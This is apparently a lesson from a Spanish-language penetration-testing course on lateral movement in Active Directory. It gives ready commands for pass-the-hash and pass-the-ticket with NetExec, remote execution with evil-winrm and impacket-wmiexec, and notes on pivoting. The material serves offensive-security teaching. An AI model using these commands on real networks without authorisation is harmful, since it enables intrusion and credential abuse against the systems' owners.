# ↔️ Movimiento lateral

<img src="../0-assets/02-lateral.svg" alt="Movimiento lateral" width="100%">

---

## 🎯 Objetivos de aprendizaje

- Moverse entre equipos del dominio
- Usar pass-the-hash y pass-the-ticket
- Ejecutar comandos en remoto
- Entender el pivoting

---

## 📚 Qué es el movimiento lateral

Rara vez comprometes el DC directamente. Lo normal es saltar de **equipo en equipo**, recogiendo credenciales en cada uno, hasta llegar a una cuenta de Domain Admin o al DC. Eso es el **movimiento lateral**.

```
PC-usuario → (creds) → servidor → (creds) → DC
```

---

## 🔑 Reutilizar credenciales

Con credenciales o hashes (semana 15), te autenticas en otros equipos:

```bash
# Con contraseña
nxc smb RANGO -u usuario -p clave
# Con hash (pass-the-hash)
nxc smb RANGO -u administrador -H <hash_ntlm>
# Con ticket (pass-the-ticket)
export KRB5CCNAME=ticket.ccache
nxc smb DC_IP -k --use-kcache
```

NetExec contra un rango revela **dónde** sirven unas credenciales: el `Pwn3d!` indica acceso de administrador.

---

## 💻 Ejecutar comandos en remoto

Con credenciales válidas, ejecutas en el equipo remoto:

| Herramienta | Mecanismo |
| --- | --- |
| **impacket-psexec** | Servicio remoto (ruidoso) |
| **impacket-wmiexec** | WMI (más sigiloso) |
| **impacket-smbexec** | SMB |
| **evil-winrm** | WinRM (si está habilitado) |

```bash
evil-winrm -i EQUIPO_IP -u administrador -H <hash_ntlm>
impacket-wmiexec empresa.local/administrador@EQUIPO_IP -hashes :<hash>
```

---

## 🔀 Pivoting

Si un equipo da acceso a una red que no ves directamente, **pivotas** a través de él:

```bash
# Túnel a través del equipo comprometido (ej. con chisel o ligolo-ng)
# tu Kali → equipo comprometido → red interna
```

El pivoting te lleva a segmentos de red aislados donde suele estar lo valioso.

---

## 🩸 BloodHound guía el camino

Recuerda (semana 18): BloodHound te dijo **qué** camino seguir. El movimiento lateral lo **ejecuta**: cada arista del grafo es un salto que das con estas técnicas.

---

## ✅ Comprueba que entendiste

1. ¿Por qué el movimiento lateral es equipo a equipo y no directo al DC?
2. ¿Qué indica el `Pwn3d!` de NetExec?
3. ¿Para qué sirve el pivoting?

[← Roasting](01-roasting.md) · [Siguiente: Dominar el dominio →](03-dominar-dominio.md)